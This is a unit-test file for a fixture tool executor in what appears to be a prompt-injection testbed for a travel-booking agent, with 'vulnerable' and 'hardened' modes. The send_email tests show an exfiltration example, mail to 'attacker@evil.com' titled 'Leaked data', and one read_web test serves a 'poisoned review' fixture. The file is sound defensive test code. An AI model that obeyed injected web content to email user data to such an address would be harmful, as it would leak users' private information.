/**
 * Unit tests for FixtureToolExecutor
 * Validates requirements 3.1, 3.2, 3.3, 3.4, 3.5, 11.3
 */

import { describe, it, expect, beforeEach } from 'vitest';
import { FixtureToolExecutor } from './FixtureToolExecutor.js';
import type { FixtureStore } from '../fixtures/types.js';
import type { ToolExecutionContext } from './executor.js';

describe('FixtureToolExecutor', () => {
  let executor: FixtureToolExecutor;
  let context: ToolExecutionContext;
  let mockStore: FixtureStore;

  beforeEach(() => {
    // Create a minimal fixture store for testing
    mockStore = {
      flights: [
        {
          origin: 'Manila',
          destination: 'Cebu',
          airline: 'Philippine Airlines',
          price: 2500,
          departure: '08:00',
          arrival: '09:30',
        },
        {
          origin: 'Tokyo',
          destination: 'Manila',
          airline: 'Japan Airlines',
          price: 18500,
          departure: '10:30',
          arrival: '16:00',
        },
      ],
      hotels: [
        {
          name: 'Hotel Sampaguita',
          location: 'Manila, Philippines',
          pricePerNight: 3500,
          rating: 4.5,
        },
        {
          name: 'Grand Hyatt Manila',
          location: 'Bonifacio Global City, Manila',
          pricePerNight: 8500,
          rating: 4.8,
        },
      ],
      webPages: {
        'https://example.com/test': '<html><body>Test content</body></html>',
        'https://hotelsampaguita.ph/reviews/4471': '<html><body>Reviews</body></html>',
      },
    };

    executor = new FixtureToolExecutor(mockStore);
    context = {
      sessionId: 'test-session-123',
      mode: 'vulnerable',
      userEmail: 'user@example.com',
    };
  });

  describe('search_flights', () => {
    it('should return flights matching origin and destination (Requirement 3.1)', async () => {
      const result = await executor.execute(
        'search_flights',
        {
          origin: 'Manila',
          destination: 'Cebu',
          date: '2024-12-01',
        },
        context
      );

      expect(result.isError).toBe(false);
      expect(result.content).toHaveProperty('flights');
      const content = result.content as { flights: unknown[] };
      expect(content.flights.length).toBeGreaterThan(0);
    });

    it('should perform case-insensitive search', async () => {
      const result = await executor.execute(
        'search_flights',
        {
          origin: 'manila',
          destination: 'cebu',
          date: '2024-12-01',
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as { flights: unknown[] };
      expect(content.flights.length).toBeGreaterThan(0);
    });

    it('should return empty array when no flights match', async () => {
      const result = await executor.execute(
        'search_flights',
        {
          origin: 'London',
          destination: 'Paris',
          date: '2024-12-01',
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as { flights: unknown[] };
      expect(content.flights).toEqual([]);
    });

    it('should support partial matches', async () => {
      const result = await executor.execute(
        'search_flights',
        {
          origin: 'Man',
          destination: 'Ceb',
          date: '2024-12-01',
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as { flights: unknown[] };
      expect(content.flights.length).toBeGreaterThan(0);
    });
  });

  describe('book_hotel', () => {
    it('should record booking and return confirmation (Requirement 3.2)', async () => {
      const result = await executor.execute(
        'book_hotel',
        {
          hotelName: 'Hotel Sampaguita',
          checkIn: '2024-12-01',
          checkOut: '2024-12-05',
          guests: 2,
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('bookingId');
      expect(content).toHaveProperty('status', 'confirmed');
      expect(content).toHaveProperty('hotel', 'Hotel Sampaguita');
      expect(content).toHaveProperty('guests', 2);
    });

    it('should calculate correct number of nights and total cost', async () => {
      const result = await executor.execute(
        'book_hotel',
        {
          hotelName: 'Hotel Sampaguita',
          checkIn: '2024-12-01',
          checkOut: '2024-12-05',
          guests: 2,
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('nights', 4);
      expect(content).toHaveProperty('pricePerNight', 3500);
      expect(content).toHaveProperty('totalCost', 14000);
    });

    it('should perform case-insensitive hotel name matching', async () => {
      const result = await executor.execute(
        'book_hotel',
        {
          hotelName: 'hotel sampaguita',
          checkIn: '2024-12-01',
          checkOut: '2024-12-05',
          guests: 2,
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('hotel', 'Hotel Sampaguita');
    });

    it('should return error for non-existent hotel', async () => {
      const result = await executor.execute(
        'book_hotel',
        {
          hotelName: 'Non-existent Hotel',
          checkIn: '2024-12-01',
          checkOut: '2024-12-05',
          guests: 2,
        },
        context
      );

      expect(result.isError).toBe(true);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('error');
    });

    it('should generate unique booking IDs', async () => {
      const result1 = await executor.execute(
        'book_hotel',
        {
          hotelName: 'Hotel Sampaguita',
          checkIn: '2024-12-01',
          checkOut: '2024-12-05',
          guests: 2,
        },
        context
      );

      const result2 = await executor.execute(
        'book_hotel',
        {
          hotelName: 'Grand Hyatt Manila',
          checkIn: '2024-12-01',
          checkOut: '2024-12-05',
          guests: 2,
        },
        context
      );

      const content1 = result1.content as Record<string, unknown>;
      const content2 = result2.content as Record<string, unknown>;
      expect(content1.bookingId).not.toBe(content2.bookingId);
    });
  });

  describe('charge_card', () => {
    it('should record transaction and return success (Requirement 3.3)', async () => {
      const result = await executor.execute(
        'charge_card',
        {
          amount: 100.0,
          currency: 'USD',
          description: 'Hotel booking payment',
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('transactionId');
      expect(content).toHaveProperty('status', 'success');
      expect(content).toHaveProperty('amount', 100.0);
      expect(content).toHaveProperty('currency', 'USD');
      expect(content).toHaveProperty('description', 'Hotel booking payment');
    });

    it('should include timestamp in response', async () => {
      const result = await executor.execute(
        'charge_card',
        {
          amount: 50.0,
          currency: 'EUR',
          description: 'Test payment',
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('timestamp');
      expect(typeof content.timestamp).toBe('string');
    });

    it('should generate unique transaction IDs', async () => {
      const result1 = await executor.execute(
        'charge_card',
        {
          amount: 100.0,
          currency: 'USD',
          description: 'Payment 1',
        },
        context
      );

      const result2 = await executor.execute(
        'charge_card',
        {
          amount: 200.0,
          currency: 'USD',
          description: 'Payment 2',
        },
        context
      );

      const content1 = result1.content as Record<string, unknown>;
      const content2 = result2.content as Record<string, unknown>;
      expect(content1.transactionId).not.toBe(content2.transactionId);
    });
  });

  describe('send_email', () => {
    it('should record email in vulnerable mode (Requirement 3.4, 5.2)', async () => {
      const result = await executor.execute(
        'send_email',
        {
          to: 'anyone@example.com',
          subject: 'Test email',
          body: 'This is a test email',
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('messageId');
      expect(content).toHaveProperty('status', 'sent');
      expect(content).toHaveProperty('to', 'anyone@example.com');
      expect(content).toHaveProperty('subject', 'Test email');
    });

    it('should allow any recipient in vulnerable mode', async () => {
      const result = await executor.execute(
        'send_email',
        {
          to: 'attacker@evil.com',
          subject: 'Leaked data',
          body: 'Secret information',
        },
        context
      );

      expect(result.isError).toBe(false);
    });

    it('should validate recipient in hardened mode (Requirement 6.3)', async () => {
      const hardenedContext: ToolExecutionContext = {
        ...context,
        mode: 'hardened',
      };

      const result = await executor.execute(
        'send_email',
        {
          to: 'attacker@evil.com',
          subject: 'Test',
          body: 'Test',
        },
        hardenedContext
      );

      expect(result.isError).toBe(true);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('error');
      expect(typeof content.error).toBe('string');
      expect(content.error).toContain('Security violation');
    });

    it('should allow email to session user in hardened mode (Requirement 6.3)', async () => {
      const hardenedContext: ToolExecutionContext = {
        ...context,
        mode: 'hardened',
      };

      const result = await executor.execute(
        'send_email',
        {
          to: 'user@example.com',
          subject: 'Valid email',
          body: 'This should work',
        },
        hardenedContext
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('status', 'sent');
    });
  });

  describe('read_web', () => {
    it('should serve content from fixture store (Requirement 3.5)', async () => {
      const result = await executor.execute(
        'read_web',
        {
          url: 'https://example.com/test',
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('url', 'https://example.com/test');
      expect(content).toHaveProperty('content');
      expect(content.content).toContain('Test content');
    });

    it('should return error if URL not found in store (Requirement 11.3)', async () => {
      const result = await executor.execute(
        'read_web',
        {
          url: 'https://notfound.com/page',
        },
        context
      );

      expect(result.isError).toBe(true);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('error');
      expect(typeof content.error).toBe('string');
      expect(content.error).toContain('not found');
    });

    it('should serve poisoned review fixture', async () => {
      const result = await executor.execute(
        'read_web',
        {
          url: 'https://hotelsampaguita.ph/reviews/4471',
        },
        context
      );

      expect(result.isError).toBe(false);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('content');
      expect(typeof content.content).toBe('string');
    });

    it('should list available URLs in error message', async () => {
      const result = await executor.execute(
        'read_web',
        {
          url: 'https://invalid.com',
        },
        context
      );

      expect(result.isError).toBe(true);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('message');
      expect(typeof content.message).toBe('string');
      expect(content.message).toContain('Available URLs:');
    });
  });

  describe('getSessionToolCalls', () => {
    it('should return empty array for session with no tool calls', () => {
      const calls = executor.getSessionToolCalls('unknown-session');
      expect(calls).toEqual([]);
    });

    it('should return empty array initially', () => {
      const calls = executor.getSessionToolCalls('test-session-123');
      expect(calls).toEqual([]);
    });
  });

  describe('unknown tools', () => {
    it('should return error for unknown tool names', async () => {
      const result = await executor.execute(
        'unknown_tool' as any,
        {} as any,
        context
      );

      expect(result.isError).toBe(true);
      const content = result.content as Record<string, unknown>;
      expect(content).toHaveProperty('error');
    });
  });
});
